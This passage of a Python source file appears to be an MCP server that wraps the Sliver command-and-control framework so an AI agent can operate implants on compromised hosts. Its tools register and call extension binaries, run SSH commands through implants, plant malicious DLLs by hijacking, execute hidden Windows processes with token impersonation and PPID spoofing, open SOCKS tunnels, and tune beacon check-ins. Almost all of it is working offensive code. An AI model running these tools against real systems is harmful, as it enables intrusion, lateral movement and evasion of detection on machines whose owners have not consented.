        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    await _require_wg(implant_id, implant_type)
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.WGTCPForwardersReq()
    result = await interactive._stub.WGListForwarders(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def wg_list_socks_servers(
    implant_id: str, implant_type: str = "session"
) -> str:
    """List active WireGuard SOCKS servers. Requires a WireGuard transport implant; returns UNIMPLEMENTED on non-WG sessions.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    await _require_wg(implant_id, implant_type)
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.WGSocksServersReq()
    result = await interactive._stub.WGListSocksServers(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# EXTENSIONS
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_register_extension(
    implant_id: str, name: str, data_b64: str, os_target: str,
    init_func: str = "", implant_type: str = "session",
) -> str:
    """Register an extension with the implant.

    Args:
        implant_id: Session or beacon ID.
        name: Extension name.
        data_b64: Base64-encoded extension binary.
        os_target: Target OS.
        init_func: Init function name.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.RegisterExtensionReq(
        Name=name, Data=base64.b64decode(data_b64), OS=os_target, Init=init_func,
    )
    result = await interactive._stub.RegisterExtension(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_call_extension(
    implant_id: str, name: str, export: str, args_b64: str = "",
    implant_type: str = "session",
) -> str:
    """Call a registered extension function.

    Args:
        implant_id: Session or beacon ID.
        name: Extension name.
        export: Export/function name to call.
        args_b64: Base64-encoded arguments.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    args_data = base64.b64decode(args_b64) if args_b64 else b""
    req = sliver_pb2.CallExtensionReq(Name=name, Export=export, Args=args_data)
    result = await interactive._stub.CallExtension(
        interactive._request(req), timeout=interactive.timeout
    )
    return _format_implant_result(result, {"Output": "b64"})


@mcp.tool()
@_safe_tool
async def implant_list_extensions(
    implant_id: str, implant_type: str = "session"
) -> str:
    """List extensions registered on the implant.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.ListExtensionsReq()
    result = await interactive._stub.ListExtensions(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# SSH
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_run_ssh_command(
    implant_id: str, hostname: str, port: int, command: str,
    username: str, password: str = "", priv_key_b64: str = "",
    implant_type: str = "session",
) -> str:
    """Run an SSH command through the implant.

    Args:
        implant_id: Session or beacon ID.
        hostname: SSH target hostname.
        port: SSH port.
        command: Command to execute.
        username: SSH username.
        password: SSH password (if using password auth).
        priv_key_b64: Base64-encoded SSH private key (if using key auth).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    priv_key = base64.b64decode(priv_key_b64) if priv_key_b64 else b""
    req = sliver_pb2.SSHCommandReq(
        Hostname=hostname, Port=port, Command=command,
        Username=username, Password=password, PrivKey=priv_key,
    )
    result = await interactive._stub.RunSSHCommand(
        interactive._request(req), timeout=interactive.timeout
    )
    return _format_implant_result(result, {"Stdout": "text", "Stderr": "text"})


# ═══════════════════════════════════════════════════════════════════════
# DLL HIJACK
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_hijack_dll(
    implant_id: str, reference_dll_path: str, target_path: str,
    profile_name: str, reference_dll_b64: str = "",
    implant_type: str = "session",
) -> str:
    """DLL hijack attack — plant a malicious DLL (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        reference_dll_path: Path to the reference DLL on the target.
        target_path: Path where the hijacked DLL will be written.
        profile_name: Implant profile name to generate the DLL from.
        reference_dll_b64: Base64-encoded reference DLL (optional).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    ref_data = base64.b64decode(reference_dll_b64) if reference_dll_b64 else b""
    req = client_pb2.DllHijackReq(
        ReferenceDLLPath=reference_dll_path, TargetLocation=target_path,
        ProfileName=profile_name, ReferenceDLL=ref_data,
    )
    result = await interactive._stub.HijackDLL(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# RECONFIGURE IMPLANT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_reconfigure(
    implant_id: str, reconnect_interval: int = 0,
    beacon_interval: int = 0, beacon_jitter: int = 0,
    implant_type: str = "session",
) -> str:
    """Reconfigure an implant's connection parameters.

    Args:
        implant_id: Session or beacon ID.
        reconnect_interval: Reconnect interval in seconds (0 to keep current).
        beacon_interval: Beacon check-in interval in seconds (0 to keep current).
        beacon_jitter: Beacon jitter in seconds (0 to keep current).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.ReconfigureReq(
        ReconnectInterval=reconnect_interval,
        BeaconInterval=beacon_interval,
        BeaconJitter=beacon_jitter,
    )
    result = await interactive._stub.Reconfigure(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# SOCKS PROXY
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def create_socks_proxy(implant_id: str) -> str:
    """Create a SOCKS5 proxy tunnel through an active session. Registers the tunnel
    on the Sliver server. Returns the TunnelID needed to relay traffic via the
    SocksProxy stream RPC, and to close the tunnel later.

    Note: requires an active session (not beacon). The Sliver server manages the
    tunnel; use the returned TunnelID with close_socks_proxy to tear it down.

    Args:
        implant_id: Session ID (sessions only — beacons not supported for SOCKS).
    """
    interactive = await _interact_session(implant_id)
    req = sliver_pb2.Socks(SessionID=interactive.session_id)
    result = await interactive._stub.CreateSocks(req, timeout=interactive.timeout)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def close_socks_proxy(implant_id: str, tunnel_id: int) -> str:
    """Close a SOCKS5 proxy tunnel (session-only — no beacon support).

    Args:
        implant_id: Session ID (not beacon ID).
        tunnel_id: Tunnel ID returned by create_socks_proxy.
    """
    interactive = await _interact_session(implant_id)
    req = sliver_pb2.Socks(TunnelID=tunnel_id, SessionID=interactive.session_id)
    await interactive._stub.CloseSocks(req, timeout=interactive.timeout)
    return json.dumps({"status": "closed", "tunnel_id": tunnel_id})


# ═══════════════════════════════════════════════════════════════════════
# EXECUTE WINDOWS (HIDDEN WINDOW)
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_execute_windows(
    implant_id: str, exe: str, args: str = "",
    output: bool = True, use_token: bool = False, ppid: int = 0,
    implant_type: str = "session",
) -> str:
    """Execute a Windows command with extended options (Windows only). Supports token impersonation and PPID spoofing.
    Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        exe: Binary path to execute.
        args: Arguments string.
        output: Capture output.
        use_token: Use current impersonation token.
        ppid: Parent PID for PPID spoofing (0 = default).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.ExecuteWindowsReq(
        Path=exe, Args=args, Output=output,
        UseToken=use_token, PPid=ppid,
    )
    result = await interactive._stub.ExecuteWindows(
        interactive._request(req), timeout=interactive.timeout
    )
    return _format_implant_result(result, {"Stdout": "text", "Stderr": "text"})


# ═══════════════════════════════════════════════════════════════════════
# OPEN / CLOSE SESSIONS FROM BEACONS
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def open_session_from_beacon(beacon_id: str, delay: int = 0) -> str:
    """Open an interactive session from a beacon. The beacon will spawn an interactive
    session on its next check-in.

    Args:
        beacon_id: The beacon ID to open a session from.
        delay: Delay in seconds before opening (0 for immediate on next check-in).
    """
    interactive = await _interact_beacon(beacon_id)
    req = sliver_pb2.OpenSession(Delay=delay)
    result = await interactive._stub.OpenSession(
        interactive._request(req), timeout=interactive.timeout
    )
    return _format_implant_result(result)


@mcp.tool()
@_safe_tool
async def close_interactive_session(session_id: str) -> str:
    """Close an interactive session (the implant reverts to beacon mode if it was a beacon).

    Args:
        session_id: The session ID to close.
    """
    client = await _get_client()
    req = sliver_pb2.CloseSession()
    req.Request.SessionID = session_id
    req.Request.Timeout = 60
    await client._stub.CloseSession(req)
    return json.dumps({"status": "closed", "session_id": session_id})


# ═══════════════════════════════════════════════════════════════════════
# ENTRY POINT
# ═══════════════════════════════════════════════════════════════════════

if __name__ == "__main__":
    mcp.run(transport="stdio")
